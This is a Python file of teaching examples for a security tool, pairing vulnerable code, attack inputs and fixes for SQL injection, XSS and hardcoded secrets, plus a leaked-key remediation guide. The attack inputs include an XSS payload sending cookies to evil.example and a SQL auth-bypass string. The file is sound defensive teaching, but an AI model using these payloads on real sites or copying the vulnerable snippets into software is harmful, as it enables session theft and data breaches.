"""Educational Proof-of-Bug examples and Leaked Key remediation guide."""

PROOF_OF_BUG_EXAMPLES: dict[str, dict] = {
    "sql_injection": {
        "category": "sql_injection",
        "title": "Proof of Bug: SQL Injection",
        "vulnerable_code": 'cursor.execute(f"SELECT id, email FROM users WHERE username = \'{username}\'")',
        "attack_input": "' OR '1'='1",
        "why_it_fails": (
            "String formatting merges user input directly into the SQL command. "
            "Quotes in the input break out of the string literal and change the query logic, "
            "allowing an attacker to dump all rows or bypass authentication."
        ),
        "fixed_code": 'cursor.execute("SELECT id, email FROM users WHERE username = %s", (username,))',
        "how_fix_helps": (
            "Parameterized queries send the SQL template and the user value separately. "
            "The database treats the input strictly as data, never as executable SQL."
        ),
    },
    "xss": {
        "category": "xss",
        "title": "Proof of Bug: Cross-Site Scripting (XSS)",
        "vulnerable_code": "profileBioEl.innerHTML = userInput;",
        "attack_input": '<img src="x" onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">',
        "why_it_fails": (
            "Assigning untrusted input to innerHTML tells the browser to parse it as live HTML and JavaScript. "
            "Event handlers like onerror execute in the victim's session with access to page state."
        ),
        "fixed_code": "profileBioEl.textContent = userInput;",
        "how_fix_helps": (
            "textContent inserts characters as plain text rather than HTML markup, "
            "so tags like <script> or <img> are rendered harmlessly instead of executed."
        ),
    },
    "hardcoded_secret": {
        "category": "hardcoded_secret",
        "title": "Proof of Bug: Hardcoded Secret",
        "vulnerable_code": 'STRIPE_KEY = "sk_live_example_never_commit_real_keys"',
        "attack_input": "git log -p -S 'sk_live_'",
        "why_it_fails": (
            "Any secret committed to a repository remains in Git history even after you delete the line in a later commit. "
            "Anyone who clones or forks the repo (or automated bots scanning public repos) can extract it."
        ),
        "fixed_code": 'STRIPE_KEY = os.environ["STRIPE_KEY"]  # Loaded from .env (in .gitignore) or secret manager',
        "how_fix_helps": (
            "Reading credentials from environment variables keeps secrets out of source code and Git history, "
            "and makes key rotation possible without editing code."
        ),
    },
}


LEAKED_KEY_GUIDE: dict = {
    "title": "Leaked Secret & Key Remediation Guide",
    "warning": "Code Doctor never tests whether a leaked key is active. Treat every exposed key as compromised.",
    "steps": [
        {
            "step": 1,
            "title": "Revoke the leaked key immediately",
            "details": (
                "Open the service dashboard (GitHub, AWS IAM, Stripe, OpenAI, etc.) and revoke or deactivate "
                "the exposed token/key right away. Deleting it from code alone does NOT stop abuse."
            ),
        },
        {
            "step": 2,
            "title": "Create a new key with minimum permissions",
            "details": (
                "Generate a replacement key scoped only to the exact permissions and environments your app needs "
                "(principle of least privilege), and set an expiration date if supported."
            ),
        },
        {
            "step": 3,
            "title": "Update your app to use environment variables",
            "details": (
                "Store the new key in a local .env file (listed in .gitignore) or your cloud host's secret manager, "
                "and add a placeholder entry to .env.example."
            ),
            "commands": [
                "echo '.env' >> .gitignore",
                "# Replace hardcoded string with os.environ['MY_API_KEY'] or process.env.MY_API_KEY",
            ],
        },
        {
            "step": 4,
            "title": "Clean Git history and notify collaborators",
            "details": (
                "Remove the secret from past commits using git-filter-repo (recommended) or BFG Repo-Cleaner, "
                "then force-push and ask teammates to re-clone."
            ),
            "commands": [
                "pip install git-filter-repo",
                "git filter-repo --replace-text expressions.txt --force",
                "git push --force --all",
            ],
        },
    ],
}


def get_proof_of_bug(category: str) -> dict | None:
    return PROOF_OF_BUG_EXAMPLES.get(category)
